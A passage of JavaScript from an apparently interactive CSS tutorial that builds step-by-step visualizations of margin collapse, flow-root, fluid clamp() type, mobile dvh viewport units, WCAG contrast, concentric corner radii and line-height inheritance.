                { stage: stackHTML(layoutStageSVG(760, 196, "Block flow: <p> above <h2>", [{ x: 230, y: 36, w: 300, h: 40, label: "p  margin-bottom: 24px", state: "n-act" }, { x: 230, y: 116, w: 300, h: 40, label: "h2  margin-top: 40px", state: "n-act" }], [{ x: 380, y: 100, text: "gap = ?" }]), factRow("naive sum", [{ t: "24 + 40 = 64px", c: "is-cmp" }])), note: "Margins sit outside the border. A <code>&lt;p&gt;</code> with <code>margin-bottom: 24px</code> is followed by an <code>&lt;h2&gt;</code> with <code>margin-top: 40px</code>. Is the gap <code>64px</code>?" },
                { stage: stackHTML(layoutStageSVG(760, 172, "Vertical margins collapse", [{ x: 230, y: 36, w: 300, h: 40, label: "p", state: "n-done" }, { x: 230, y: 116, w: 300, h: 40, label: "h2", state: "n-done" }], [{ x: 380, y: 100, text: "gap = max(24, 40) = 40px" }]), factRow("collapse", [{ t: "40px, not 64px", c: "is-done" }, { t: "not in flex or grid", c: "is-cmp" }])), note: "No. Adjacent vertical margins collapse to the larger one, <code>40px</code>. Horizontal margins and margins of flex or grid items do not collapse." },
                { stage: stackHTML(codeHTML(["button:focus-visible {", "  outline: 2px solid #38bdf8;", "  outline-offset: 2px;", "}"], { 1: "is-act", 2: "is-act" }), factRow("layout", [{ t: "box stays 300px", c: "is-done" }, { t: "no reflow", c: "is-done" }])), note: "<code>outline</code> is painted outside the border and takes no space. A focus ring can appear without moving anything." },
                { stage: draw("border-box keeps the outer width", 20, 2, "n-done", "content 256px"), note: "<b>Conclusion.</b> <code>border-box</code> locks the outer size at <code>300px</code>. Margins collapse only vertically in block flow, and <code>outline</code> has no layout cost." },
            ]);
        },
    };

    VIZ["q07-margin-collapse-leak"] = {
        title: "Parent-Child Top Margin Leak vs display: flow-root Containment",
        legend: [["lg-out", "leaked 21.44px gap outside hero"], ["lg-done", "contained BFC + unclipped"]],
        options: [
            { value: "flow-root", label: "Optimal: display: flow-root + Container Padding" },
            { value: "leak", label: "Baseline: Borderless Block Parent (21.44px White Gap!)" },
        ],
        build(opt = "flow-root") {
            const view = (title, heroY, heroState, h1Y, extra = []) =>
                layoutStageSVG(760, 200, title, [
                    { x: 40, y: heroY, w: 680, h: 170 - heroY, label: "", state: heroState },
                    { x: 70, y: h1Y, w: 320, h: 36, label: "<h1>Zero-Trust Mesh</h1>", state: "n-act" },
                    ...extra,
                ]);
            const step = (css, marks, pic, note) => ({ stage: stackHTML(codeHTML(css, marks), pic), note });
            const base = [".hero { background: #111827 }", "h1 { margin-block: 0.67em }  /* browser default */"];
            if (opt === "leak") {
                return buildTraceFrames([
                    step(base, {}, factRow("markup", [{ t: '<section class="hero"> <h1>' }, { t: "body margin: 0" }]), "A dark <code>.hero</code> section holds an <code>&lt;h1&gt;</code>. The section has no border and no padding."),
                    step(base, { 1: "is-act" }, factRow("h1 margin", [{ t: "0.67 x 32px = 21.44px", c: "is-act" }]), "The browser gives <code>h1</code> a default margin of <code>0.67em</code>. At <code>32px</code> that is <code>21.44px</code> above the heading."),
                    step(base, {}, view("What the author expects", 34, "n-cmp", 72), "The author expects the dark box to start at the top, with <code>21.44px</code> of dark space above the heading."),
                    step(base, { 0: "is-cmp" }, factRow("top edge of .hero", [{ t: "no border", c: "is-bad" }, { t: "no padding", c: "is-bad" }, { t: "not a BFC", c: "is-bad" }]), "Nothing separates the top edge of the parent from the top margin of its first child. In this case the two margins are adjoining and collapse."),
                    step(base, { 1: "is-act" }, view("Margin escapes the parent", 70, "n-cmp", 70), "The child margin moves outside the parent. The <code>&lt;h1&gt;</code> touches the top of <code>.hero</code>, and the whole section is pushed down."),
                    step(base, {}, view("White stripe above the hero", 70, "n-cmp", 70, [{ x: 40, y: 34, w: 680, h: 30, label: "21.44px white stripe", state: "n-out" }]), "The page background shows through as a white stripe. <code>.hero</code> measures <code>offsetTop = 21.44px</code>, not <code>0</code>."),
                    step([".hero { overflow: hidden }"], { 0: "is-act" }, factRow("side effect", [{ t: "leak stops", c: "is-done" }, { t: "dropdown inside is clipped", c: "is-bad" }]), "A common patch is <code>overflow: hidden</code>. It does contain the margin, but it also cuts off dropdowns and shadows that stick out."),
                    step(base, { 0: "is-out" }, view("Diagnosis: no fence at the top edge", 70, "n-out", 70), "<b>Conclusion.</b> A first child margin leaks through a parent that has no top border, padding or formatting context. Use <code>display: flow-root</code> or let the parent own the spacing."),
                ]);
            }
            const fix1 = [".hero-clean { display: flow-root }"];
            const fix2 = [fix1[0], ".hero-clean { padding-block: 48px }", ".hero-clean > :first-child {", "  margin-block-start: 0 }"];
            return buildTraceFrames([
                step(base, {}, view("Before: the margin leaks", 70, "n-cmp", 70, [{ x: 40, y: 34, w: 680, h: 30, label: "21.44px white stripe", state: "n-out" }]), "Start with the bug: the heading margin of <code>21.44px</code> escapes and leaves a white stripe above the dark hero."),
                step(fix1, { 0: "is-act" }, factRow("new formatting context", [{ t: "flow-root", c: "is-act" }, { t: "child margins stay inside" }]), "<code>display: flow-root</code> makes the section a new Block Formatting Context. A child margin cannot collapse through its edge."),
                step(fix1, { 0: "is-done" }, view("Margin now stays inside", 34, "n-done", 62), "The dark box starts at <code>y = 0</code>. The <code>21.44px</code> is now dark space inside the hero."),
                step(fix1, {}, factRow("compared with overflow: hidden", [{ t: "no clipping", c: "is-done" }, { t: "no scroll container", c: "is-done" }]), "Unlike <code>overflow: hidden</code>, <code>flow-root</code> has no clipping or scrolling side effect, so popovers stay visible."),
                step(fix1, { 0: "is-done" }, view("A popover may still stick out", 34, "n-done", 62, [{ x: 440, y: 150, w: 240, h: 36, label: "dropdown: fully visible", state: "n-cmp" }]), "A dropdown that reaches below the hero is drawn in full. With <code>overflow: hidden</code> the part outside the box would be cut off."),
                step(fix2, { 1: "is-act" }, view("padding-block: 48px", 34, "n-done", 112), "Next, give the spacing to the parent with <code>48px</code> of padding. The child margin would still add to it: <code>48 + 21.44 = 69.44px</code>."),
                step(fix2, { 2: "is-act", 3: "is-act" }, view("first child margin: 0", 34, "n-done", 90), "Zero the first child margin. The space above the heading is now exactly the <code>48px</code> padding."),
                step(fix2, { 0: "is-done", 1: "is-done" }, factRow("result", [{ t: "offsetTop = 0", c: "is-done" }, { t: "inner space 48px", c: "is-done" }, { t: "0 clipped popovers", c: "is-done" }]), "<b>Conclusion.</b> <code>display: flow-root</code> contains child margins without side effects, and container padding keeps the spacing in one place."),
            ]);
        },
    };

    VIZ["t08-fluid-clamp"] = {
        title: "Fluid Sizing Curve: clamp(1rem, 2vw + 0.625rem, 1.75rem) Across Viewports",
        legend: [["lg-cmp", "clamped at floor/ceiling"], ["lg-act", "fluid linear ramp"], ["lg-done", "200% zoom accessible"]],
        build() {
            const vws = [280, 320, 560, 750, 900, 1200, 1600];
            const vals = vws.map((vw) => Number(Math.max(16, Math.min(0.02 * vw + 10, 28)).toFixed(1)));
            /* bars for the first n viewports, the last one marked */
            const chart = (n, cls, fact, factCls) =>
                stackHTML(
                    barsHTML(vals.slice(0, n), { [n - 1]: cls }),
                    cellsHTML(vws.slice(0, n).map((w) => `${w}px`), { [n - 1]: cls }),
                    factRow(`viewport ${vws[n - 1]}px`, [{ t: fact, c: factCls }])
                );
            const code = ["font-size: clamp(", "  1rem,               /* floor 16px */", "  2vw + 0.625rem,     /* preferred  */", "  1.75rem);           /* cap 28px   */"];
            return buildTraceFrames([
                { stage: codeHTML(code), note: "<code>clamp(MIN, PREFERRED, MAX)</code> returns the preferred value, but never below MIN or above MAX. Here <code>1rem = 16px</code>, so the range is <code>16px</code> to <code>28px</code>." },
                { stage: chart(1, "is-cmp", "5.6 + 10 = 15.6, floor gives 16px", "is-cmp"), note: "At <code>280px</code> the preferred value is <code>2vw + 10px = 15.6px</code>. That is below the floor, so the font stays at <code>16px</code>." },
                { stage: chart(2, "is-active", "6.4 + 10 = 16.4px", "is-act"), note: "At <code>320px</code> the preferred value is <code>16.4px</code>. It is inside the range, so it is used as is. Fluid growth started at <code>300px</code>." },
                { stage: chart(3, "is-active", "11.2 + 10 = 21.2px", "is-act"), note: "At <code>560px</code> the result is <code>21.2px</code>. Each extra <code>100px</code> of width adds <code>2px</code> of font size." },
                { stage: chart(4, "is-active", "15 + 10 = 25px", "is-act"), note: "At <code>750px</code> (tablet) the result is <code>25px</code>. No media query was needed." },
                { stage: chart(5, "is-active", "18 + 10 = 28px = cap", "is-act"), note: "At <code>900px</code> the preferred value reaches the cap, <code>28px</code>." },
                { stage: chart(6, "is-cmp", "24 + 10 = 34, cap gives 28px", "is-cmp"), note: "At <code>1200px</code> the preferred value would be <code>34px</code>. The cap holds it at <code>28px</code>." },
                { stage: chart(7, "is-cmp", "42px wanted, still 28px", "is-cmp"), note: "At <code>1600px</code> and wider the size stays <code>28px</code>, so headings never grow huge." },
                { stage: factRow("browser zoom", [{ t: "font-size: 4vw ignores zoom", c: "is-bad" }, { t: "rem parts grow with zoom", c: "is-done" }]), note: "<b>Conclusion.</b> Put a <code>rem</code> term in fluid type and use <code>rem</code> bounds, never pure <code>vw</code>, so users can still zoom text (WCAG 1.4.4)." },
            ]);
        },
    };

    VIZ["q08-viewport-dvh"] = {
        title: "Mobile Viewport Height: Classic 100vh Cutoff vs Dynamic 100dvh",
        legend: [["lg-out", "clipped behind URL bar"], ["lg-done", "flush visible composer"], ["lg-act", "adapting"]],
        options: [
            { value: "dvh", label: "Optimal: 100vh Fallback -> 100dvh + safe-area" },
            { value: "vh", label: "Baseline: height: 100vh (Bottom Bar Clipped!)" },
        ],
        build(opt = "dvh") {
            /* a phone screen lying on its side: drawn widths are shell parts, the numbers are heights */
            const phone = (title, parts) =>
                layoutStageSVG(760, 76 + parts.length * 46, title, parts.map((p, i) => ({ x: 180, y: 36 + i * 46, w: 400, h: 36, label: p[0], state: p[1] })));
            const step = (css, marks, pic, note) => ({ stage: stackHTML(codeHTML(css, marks), pic), note });
            if (opt === "vh") {
                const css = [".chat-shell { display: flex; flex-direction: column;", "  height: 100vh }", ".messages { flex: 1; overflow-y: auto }"];
                return buildTraceFrames([
                    step(css, {}, factRow("goal", [{ t: "messages scroll" }, { t: "composer pinned at the bottom" }]), "A chat screen wants a scrolling message list and a message box that always sits at the bottom."),
                    step(css, {}, factRow("phone on first load", [{ t: "visible 660px", c: "is-done" }, { t: "URL bar 68px", c: "is-cmp" }]), "On first load the browser bar is showing, so only <code>660px</code> of page is visible."),
                    step(css, { 1: "is-act" }, factRow("100vh", [{ t: "660 + 68 = 728px", c: "is-bad" }]), "On mobile, <code>100vh</code> is the height with the bar hidden: <code>728px</code>. It does not follow the bar."),
                    step(css, { 2: "is-act" }, phone("Flex column, 728px tall", [["messages: y 0 to 676 (flex: 1)", "n-idle"], ["composer: y 676 to 728", "n-act"]]), "The message list takes all free height, so the <code>52px</code> composer lands at <code>y = 676..728</code>."),
                    step(css, { 1: "is-out" }, phone("Screen ends at y = 660", [["messages (visible part)", "n-idle"], ["URL bar covers this area", "n-cmp"], ["composer at y 676: off screen", "n-out"]]), "The visible area ends at <code>660</code>. The composer is completely below it."),
                    step(css, { 2: "is-act" }, factRow("swipe up", [{ t: ".messages takes the scroll", c: "is-cmp" }, { t: "URL bar stays", c: "is-bad" }]), "The user swipes, but the inner <code>.messages</code> list scrolls, not the page. So the bar may never retract."),
                    step(css, { 1: "is-out" }, factRow("result", [{ t: "cannot see the input", c: "is-bad" }, { t: "cannot tap Send", c: "is-bad" }]), "A new visitor cannot type a message. On a desktop browser the same code looks correct, so the bug is easy to miss."),
                    step([".chat-shell {", "  block-size: 100vh;   /* fallback */", "  block-size: 100dvh;  /* visible height */", "}"], { 2: "is-done" }, factRow("fix", [{ t: "100dvh = 660px now", c: "is-done" }]), "<b>Conclusion.</b> Do not use <code>100vh</code> alone for a full-height mobile shell. Add <code>100dvh</code>, which follows the visible height."),
                ]);
            }
            const css = [".chat-shell {", "  block-size: 100vh;", "  block-size: 100dvh;", "}", ".messages { flex: 1; min-block-size: 0; overflow-y: auto }", ".composer { padding-bottom: calc(0.75rem +", "  env(safe-area-inset-bottom, 0px)) }"];
            return buildTraceFrames([
                step(css, { 1: "is-act" }, factRow("old engine", [{ t: "knows vh only", c: "is-cmp" }, { t: "uses 100vh", c: "is-done" }]), "Declare <code>100vh</code> first. A browser that does not know <code>dvh</code> ignores the next line and keeps this one."),
                step(css, { 1: "is-out", 2: "is-act" }, factRow("modern engine", [{ t: "last valid declaration wins", c: "is-act" }, { t: "uses 100dvh", c: "is-done" }]), "A modern browser reads both lines. The later <code>100dvh</code> replaces <code>100vh</code>."),
                step(css, { 2: "is-done" }, phone("URL bar showing: 100dvh = 660px", [["messages: y 0 to 608", "n-act"], ["composer: y 608 to 660, visible", "n-done"], ["URL bar (68px), outside the shell", "n-idle"]]), "On first load <code>100dvh</code> equals the visible <code>660px</code>, so the composer sits just above the browser bar."),
                step(css, { 4: "is-act" }, phone("Long history: only .messages scrolls", [["older messages scroll out of view", "n-cmp"], ["composer stays put", "n-done"], ["URL bar", "n-idle"]]), "<code>min-block-size: 0</code> lets the flex item become smaller than its content. The history scrolls inside and cannot push the composer away."),
                step(css, { 2: "is-act" }, phone("URL bar retracted: 100dvh = 728px", [["messages: y 0 to 676 (+68px)", "n-done"], ["composer: y 676 to 728, visible", "n-done"]]), "When the bar retracts, <code>100dvh</code> grows to <code>728px</code>. The list gets the extra <code>68px</code>."),
                step(css, { 5: "is-act", 6: "is-act" }, phone("Home indicator at the bottom edge", [["messages", "n-idle"], ["composer + safe-area padding", "n-done"], ["home indicator", "n-cmp"]]), "<code>env(safe-area-inset-bottom)</code> adds padding so the Send button stays clear of the home indicator. It is usually set up with <code>viewport-fit=cover</code>."),
                step(css, {}, factRow("choose the unit", [{ t: "svh: bar showing" }, { t: "lvh: bar hidden" }, { t: "dvh: follows the bar", c: "is-done" }]), "<code>svh</code> and <code>lvh</code> are fixed sizes for the two bar states. <code>dvh</code> changes between them, which is what an app shell needs."),
                step(css, { 2: "is-done", 4: "is-done" }, factRow("result", [{ t: "composer visible in both states", c: "is-done" }]), "<b>Conclusion.</b> <code>100dvh</code> with a <code>100vh</code> fallback, <code>min-block-size: 0</code> on the scroll pane and a safe-area padding keep the input reachable."),
            ]);
        },
    };

    VIZ["t09-color-contrast-elevation"] = {
        title: "WCAG Contrast Ratios & Dark-Surface Elevation Layering",
        legend: [["lg-out", "fails WCAG AA (< 4.5:1)"], ["lg-done", "passes WCAG AA (>= 4.5:1)"], ["lg-act", "elevation cue"]],
        build() {
            const head = ["Text on #0f172a", "Luminance", "Contrast", "AA (4.5:1)"];
            const data = [["#475569", "0.089", "2.36 : 1", "FAIL"], ["#94a3b8", "0.360", "6.96 : 1", "PASS"], ["#f8fafc", "0.954", "17.1 : 1", "PASS AAA"]];
            const table = (n, last) => {
                const marks = { "0,0": "is-head", "0,1": "is-head", "0,2": "is-head", "0,3": "is-head" };
                for (let r = 1; r <= n; r++) marks[`${r},3`] = r === 1 ? "is-cmp" : "is-done";
                if (last) marks[`${n},0`] = "is-act";
                return dataGridHTML([head, ...data.slice(0, n)], marks);
            };
            const cues = (n, shadowNote) =>
                stackHTML(
                    layoutStageSVG(760, 150, "Page floor #0b0d10", [{ x: 230, y: 40, w: 300, h: 60, label: n ? "card surface #11151a" : "card: same colour as floor", state: n > 1 ? "n-done" : n ? "n-act" : "n-idle" }], shadowNote ? [{ x: 380, y: 122, text: shadowNote }] : []),
                    factRow("depth cues", [{ t: "1. lighter surface", c: n >= 1 ? "is-done" : "is-ghost" }, { t: "2. light 1px rim", c: n >= 2 ? "is-done" : "is-ghost" }, { t: "3. soft shadow", c: n >= 3 ? "is-done" : "is-ghost" }])
                );
            return buildTraceFrames([
                { stage: factRow("question", [{ t: "Can people read this text?" }, { t: "Can they see this card?" }]), note: "A dark UI has two separate problems: text must contrast with its background, and raised surfaces must look raised." },
                { stage: factRow("contrast ratio", [{ t: "(L1 + 0.05) / (L2 + 0.05)", c: "is-act" }, { t: "body text needs 4.5 : 1" }, { t: "large text 3 : 1" }]), note: "WCAG compares relative luminance, from <code>0</code> (black) to <code>1</code> (white). <code>L1</code> is the lighter colour. The background <code>#0f172a</code> is about <code>0.009</code>." },
                { stage: table(1, true), note: "<code>#475569</code> gives <code>(0.089 + 0.05) / (0.009 + 0.05) = 2.36 : 1</code>. It fails, although it may look fine on a bright monitor." },
                { stage: table(2, true), note: "<code>#94a3b8</code> reaches <code>6.96 : 1</code>. It passes AA, so it is a safe colour for muted text." },
                { stage: table(3, true), note: "<code>#f8fafc</code> reaches about <code>17 : 1</code>, above the AAA level of <code>7 : 1</code>. Use it for primary text." },
                { stage: cues(0, "black shadow on a near-black floor: hardly visible"), note: "Now depth. On a light page a drop shadow is enough. On a dark floor a black shadow almost disappears." },
                { stage: cues(1), note: "Cue 1: make the raised surface a little lighter, <code>#0b0d10</code> to <code>#11151a</code>." },
                { stage: cues(2, "border: 1px solid rgb(255 255 255 / 0.08)"), note: "Cue 2: a <code>1px</code> white border at <code>8%</code> opacity looks like light catching the edge." },
                { stage: cues(3, "0 1px 2px contact + 0 14px 28px -8px soft shadow"), note: "Cue 3: a tight contact shadow plus a soft one. The negative spread <code>-8px</code> keeps the soft shadow under the card instead of a halo at the sides." },
                { stage: stackHTML(table(3, false), factRow("icon", [{ t: '<svg stroke="currentColor">', c: "is-done" }, { t: "follows text colour on hover", c: "is-done" }])), note: "<b>Conclusion.</b> Check text contrast (<code>4.5 : 1</code> or more), build dark depth from three cues, and tie icons to the text colour with <code>currentColor</code>." },
            ]);
        },
    };

    VIZ["q09-concentric-elevation"] = {
        title: "Concentric Corner Geometry: R_inner = R_outer - Padding",
        legend: [["lg-out", "pinched equal radii"], ["lg-done", "concentric 20px / 8px radii"], ["lg-act", "computing"]],
        options: [
            { value: "concentric", label: "Optimal: calc(var(--outer-radius) - var(--pad))" },
            { value: "pinched", label: "Baseline: 16px Outer + 16px Inner (Pinched!)" },
        ],
        build(opt = "concentric") {
            const ok = opt !== "pinched";
            const R = ok ? 20 : 16;
            const r = ok ? 8 : 16;
            const pad = 12;
            /* top-left corner of the card, drawn at 5px per CSS px */
            const corner = (show) => {
                const k = 5;
                const ox = 280;
                const oy = 16;
                const end = 34 * k;
                const arc = (off, rad, state) => `<path d="M${ox + off} ${oy + end} L${ox + off} ${oy + off + rad} A${rad} ${rad} 0 0 1 ${ox + off + rad} ${oy + off} L${ox + end + 40} ${oy + off}" class="${state}" style="fill:none"/>`;
                /* labels sit to the right of the arcs, joined to their centre by a dashed line */
                const dot = (c, state, text) => `<line x1="${ox + c}" y1="${oy + c}" x2="${ox + 226}" y2="${oy + c}" class="e-idle" stroke-dasharray="3 5"/><circle cx="${ox + c}" cy="${oy + c}" r="5" class="${state}"/>` + capHTML(ox + 234, oy + c + 4, text, "start");
                let s = arc(0, R * k, "e-done");
                if (show >= 1) s += arc(pad * k, r * k, ok ? "e-done" : "e-act");
                if (show >= 2) s += dot(R * k, "n-done", `outer centre (${R}, ${R})`);
                if (show >= 3 && !ok) s += dot((pad + r) * k, "n-out", `inner centre (${pad + r}, ${pad + r})`);
                return svgHTML(760, 196, s);
            };
            const step = (show, label, items, note) => ({ stage: stackHTML(corner(show), factRow(label, items)), note });
            if (!ok) {
                return buildTraceFrames([
                    step(0, "outer card", [{ t: "border-radius: 16px", c: "is-act" }, { t: "padding: 12px" }], "A card has <code>padding: 12px</code> and <code>border-radius: 16px</code>. The picture shows its top-left corner, enlarged."),
                    step(1, "inner thumbnail", [{ t: "border-radius: 16px", c: "is-cmp" }], "The developer copies <code>16px</code> to the thumbnail inside. It starts <code>12px</code> in from both edges."),
                    step(2, "outer arc", [{ t: "centre (16, 16)", c: "is-act" }], "The outer corner is a quarter circle with radius <code>16</code>, centred <code>16px</code> in from each edge."),
                    step(3, "inner arc", [{ t: "12 + 16 = 28", c: "is-bad" }, { t: "centre (28, 28)" }], "The inner circle is centred at <code>(28, 28)</code>. The two curves turn around different points."),
                    step(3, "straight edges", [{ t: "gap = 12px", c: "is-done" }], "Along the top and left edges the frame is the expected <code>12px</code> thick."),
                    step(3, "45-degree corner", [{ t: "gap = 12 x 1.414 = 17px", c: "is-bad" }], "On the diagonal the gap grows to about <code>17px</code>, the distance between the two centres."),
                    step(3, "effect", [{ t: "frame thick at corners", c: "is-bad" }, { t: "curves look pinched", c: "is-bad" }], "The eye sees a band that is uneven: thicker in the corners than on the sides."),
                    step(2, "fix", [{ t: "inner = max(0px, 16 - 12) = 4px", c: "is-done" }], "<b>Conclusion.</b> Equal radii clash whenever there is padding. Set the inner radius to <code>outer - padding</code>, never below <code>0</code>."),
                ]);
            }
            return buildTraceFrames([
                step(0, "tokens", [{ t: "--outer-radius: 20px", c: "is-act" }, { t: "--pad: 12px" }], "Store the outer radius and the padding as custom properties on the card. The picture shows the top-left corner, enlarged."),
                step(0, "card", [{ t: "padding: var(--pad)" }, { t: "border-radius: var(--outer-radius)", c: "is-act" }], "The card uses both tokens: a <code>20px</code> corner and <code>12px</code> of padding."),
                step(1, "thumbnail", [{ t: "calc(20px - 12px) = 8px", c: "is-done" }], "The thumbnail computes <code>calc(var(--outer-radius) - var(--pad))</code>, which is <code>8px</code>."),
                step(2, "outer arc", [{ t: "centre (20, 20)", c: "is-act" }], "The outer quarter circle is centred <code>20px</code> in from each edge."),
                step(2, "inner arc", [{ t: "12 + 8 = 20", c: "is-done" }, { t: "same centre", c: "is-done" }], "The inner circle starts <code>12px</code> in and has radius <code>8</code>, so its centre is also <code>(20, 20)</code>."),
                step(2, "gap", [{ t: "straight edges 12px", c: "is-done" }, { t: "45 degrees 20 - 8 = 12px", c: "is-done" }], "With one shared centre, the gap is the difference of the radii everywhere: exactly <code>12px</code>."),
                step(2, "change a token", [{ t: "--pad: 16px", c: "is-act" }, { t: "inner becomes 4px", c: "is-done" }], "If the padding later becomes <code>16px</code>, the inner radius updates to <code>4px</code> with no other edit."),
                step(2, "rule", [{ t: "R_inner = R_outer - padding", c: "is-done" }], "<b>Conclusion.</b> Derive the inner radius from the outer one with <code>calc()</code>, so nested corners stay concentric."),
            ]);
        },
    };

    VIZ["t10-typography-measure"] = {
        title: "Line-Height Inheritance: Fixed 24px Collision vs Unitless 1.5 Multiplier",
        legend: [["lg-out", "glyph collision"], ["lg-done", "scaled line-box + 65ch measure"], ["lg-act", "inheriting"]],
        options: [
            { value: "unitless", label: "Optimal: line-height: 1.5 + max-inline-size: 65ch" },
            { value: "fixed-px", label: "Baseline: body { line-height: 24px } Collision!" },
        ],
        build(opt = "unitless") {
            const grid = (rows, marks = {}) =>
                dataGridHTML([["Element", "font-size", "line-height"], ...rows], Object.assign({ "0,0": "is-head", "0,1": "is-head", "0,2": "is-head" }, marks));
            /* two heading lines: each glyph box is `size` tall, the next one starts `lh` lower (2x scale) */
            const lines = (size, lh, title) => {
                const h = size * 1.5;
                const d = lh * 1.5;
                return layoutStageSVG(760, 44 + d + h + 20, title, [
                    { x: 130, y: 36, w: 500, h, label: "Designing Idempotent", state: lh < size ? "n-out" : "n-done" },
                    { x: 130, y: 36 + d, w: 500, h, label: "Webhook Consumers", state: lh < size ? "n-out" : "n-done" },
                ]);
            };
            const step = (css, marks, pic, note) => ({ stage: stackHTML(codeHTML(css, marks), pic), note });
            if (opt === "fixed-px") {
                const css = ["body { font-size: 16px; line-height: 24px }", "h1   { font-size: 36px }"];
                return buildTraceFrames([
                    step(css, {}, grid([["body", "16px", "?"], ["p", "16px", "?"], ["h1", "36px", "?"]]), "The page sets one line height on <code>body</code> and a large size on <code>h1</code>. Line height is inherited."),
                    step(css, { 0: "is-act" }, grid([["body", "16px", "24px"], ["p", "16px", "?"], ["h1", "36px", "?"]], { "1,2": "is-act" }), "On <code>body</code> the value is a length: <code>24px</code>. It looks like a comfortable 1.5 times the <code>16px</code> text."),
                    step(css, {}, grid([["body", "16px", "24px"], ["p", "16px", "24px"], ["h1", "36px", "?"]], { "2,2": "is-done" }), "The paragraph inherits <code>24px</code>. It has <code>16px</code> text, so it still looks fine."),
                    step(css, { 1: "is-act" }, grid([["body", "16px", "24px"], ["p", "16px", "24px"], ["h1", "36px", "24px"]], { "3,2": "is-cmp" }), "The heading inherits the same <code>24px</code>, not the ratio. Its <code>36px</code> letters are taller than their line box."),
                    step(css, { 1: "is-act" }, lines(36, 24, "h1 wraps on a phone: second line starts 24px lower"), "When the heading wraps, line 2 starts only <code>24px</code> below line 1 while the text is <code>36px</code> tall: <code>12px</code> of overlap."),
                    step(["body { font-size: 16px; line-height: 150% }"], { 0: "is-act" }, grid([["body", "16px", "150% = 24px"], ["h1", "36px", "24px"]], { "2,2": "is-cmp" }), "<code>150%</code> does not help. It is turned into <code>24px</code> on <code>body</code> first, and that length is inherited."),
                    step(css, { 0: "is-out" }, grid([["p", "16px", "24px"], ["h1", "36px", "24px"], ["small", "12px", "24px"]], { "3,2": "is-cmp" }), "Small text gets the same <code>24px</code> too, so its lines look too far apart. One length cannot suit every font size."),
                    step(["body { line-height: 1.5 }  /* no unit */"], { 0: "is-done" }, lines(36, 54, "1.5 x 36px = 54px line box"), "<b>Conclusion.</b> A length or percentage <code>line-height</code> on a parent is inherited as fixed pixels. Write a unitless number so each element scales it to its own size."),
                ]);
            }
            const css = ["body { font-size: 16px; line-height: 1.6 }", "h1, h2 { line-height: 1.15; max-inline-size: 26ch;", "  text-wrap: balance }", "p { max-inline-size: 65ch }", ".timer { font-variant-numeric: tabular-nums }"];
            return buildTraceFrames([
                step(css, { 0: "is-act" }, grid([["body", "16px", "1.6 x 16 = 25.6px"]], { "1,2": "is-act" }), "A unitless value is inherited as the number <code>1.6</code>, not as a length."),
                step(css, { 0: "is-act" }, grid([["body", "16px", "25.6px"], ["small", "12px", "19.2px"], ["h1", "36px", "57.6px"]], { "2,2": "is-done", "3,2": "is-done" }), "Each descendant multiplies <code>1.6</code> by its own font size: <code>19.2px</code> for small text, <code>57.6px</code> for a <code>36px</code> heading. Nothing collides."),
                step(css, { 1: "is-act" }, grid([["body", "16px", "25.6px"], ["h1", "36px", "1.15 x 36 = 41.4px"]], { "2,2": "is-done" }), "<code>57.6px</code> is loose for a big heading. Headings override it with a tighter <code>1.15</code>, giving <code>41.4px</code>."),
                step(css, { 1: "is-done" }, lines(36, 41.4, "h1 lines: 41.4px apart, no overlap"), "The wrapped heading now reads as one block: the lines are close but do not touch."),
                step(css, { 2: "is-act" }, layoutStageSVG(760, 140, "text-wrap: balance", [{ x: 60, y: 34, w: 300, h: 34, label: "Designing Idempotent", state: "n-done" }, { x: 60, y: 76, w: 300, h: 34, label: "Webhook Consumers", state: "n-done" }], [{ x: 560, y: 80, text: "lines of similar length" }]), "<code>text-wrap: balance</code> evens out the heading lines, so one short word is not left alone on the last line."),
                step(css, { 3: "is-act" }, layoutStageSVG(760, 140, "Wide monitor", [{ x: 40, y: 34, w: 680, h: 34, label: "no limit: very long line, eye loses its place", state: "n-out" }, { x: 40, y: 80, w: 420, h: 34, label: "65ch: comfortable measure", state: "n-done" }]), "<code>max-inline-size: 65ch</code> caps the line length. <code>1ch</code> is the width of the digit <code>0</code> in the current font."),
                step(css, { 4: "is-act" }, factRow("timer digits", [{ t: "11:11 and 00:00 same width", c: "is-done" }, { t: "no sideways jitter", c: "is-done" }]), "For changing numbers, <code>tabular-nums</code> gives every digit the same width, so a timer does not shake."),
                step(css, { 0: "is-done", 1: "is-done", 3: "is-done" }, grid([["p", "16px", "25.6px"], ["h1", "36px", "41.4px"]], { "1,2": "is-done", "2,2": "is-done" }), "<b>Conclusion.</b> Use a unitless <code>line-height</code>, tighten large headings, and limit paragraphs to about <code>65ch</code>."),
            ]);
        },
    };

    VIZ["q10-typography-fix"] = {
        title: "Article Typography Repair: Balance, 65ch Measure & Long-URL Wrapping",
        legend: [["lg-out", "orphan / overflow"], ["lg-done", "balanced & wrapped"], ["lg-act", "applying rule"]],
        options: [
            { value: "clean", label: "Optimal: 1.65 + 65ch + balance + break-word" },
            { value: "broken", label: "Baseline: 22px Line-Height + Unbounded URL" },
        ],
        build(opt = "clean") {
            const step = (css, marks, pic, note) => ({ stage: stackHTML(codeHTML(css, marks), pic), note });
            const pair = (title, a, b, state) =>
                layoutStageSVG(760, 140, title, [{ x: 100, y: 34, w: 560, h: 36, label: a, state }, { x: 100, y: 78, w: 560, h: 36, label: b, state }]);
            if (opt === "broken") {
                const css = ["body { font-size: 16px; line-height: 22px }", ".prose-bad h1 { font-size: 2.5rem }"];
                return buildTraceFrames([
                    step(css, {}, factRow("content", [{ t: "a long title" }, { t: "a paragraph" }, { t: "a long webhook URL" }]), "An article has a long title and a paragraph that contains a very long URL. The CSS sets only a body line height and a title size."),
                    step(css, { 0: "is-act" }, factRow("inherited", [{ t: "h1 line box = 22px", c: "is-cmp" }, { t: "h1 text = 40px", c: "is-cmp" }]), "<code>22px</code> is a fixed length, so the <code>2.5rem</code> (<code>40px</code>) heading inherits it unchanged."),
                    step(css, { 1: "is-act" }, pair("Title wraps: lines 22px apart, text 40px tall", "Designing Idempotent Webhook", "Consumers at Scale", "n-out"), "The two title lines overlap by <code>40 - 22 = 18px</code>."),
                    step(css, {}, pair("Greedy wrapping", "Designing Idempotent Webhook Consumers at", "Scale", "n-cmp"), "At some widths, normal wrapping fills line 1 as far as it can and leaves one short word alone on line 2."),
                    step(css, {}, layoutStageSVG(760, 116, "1440px desktop", [{ x: 30, y: 34, w: 700, h: 40, label: "paragraph runs almost the full window", state: "n-out" }]), "The paragraph has no width limit. A line about <code>1380px</code> long is tiring: the eye loses its place on the way back."),
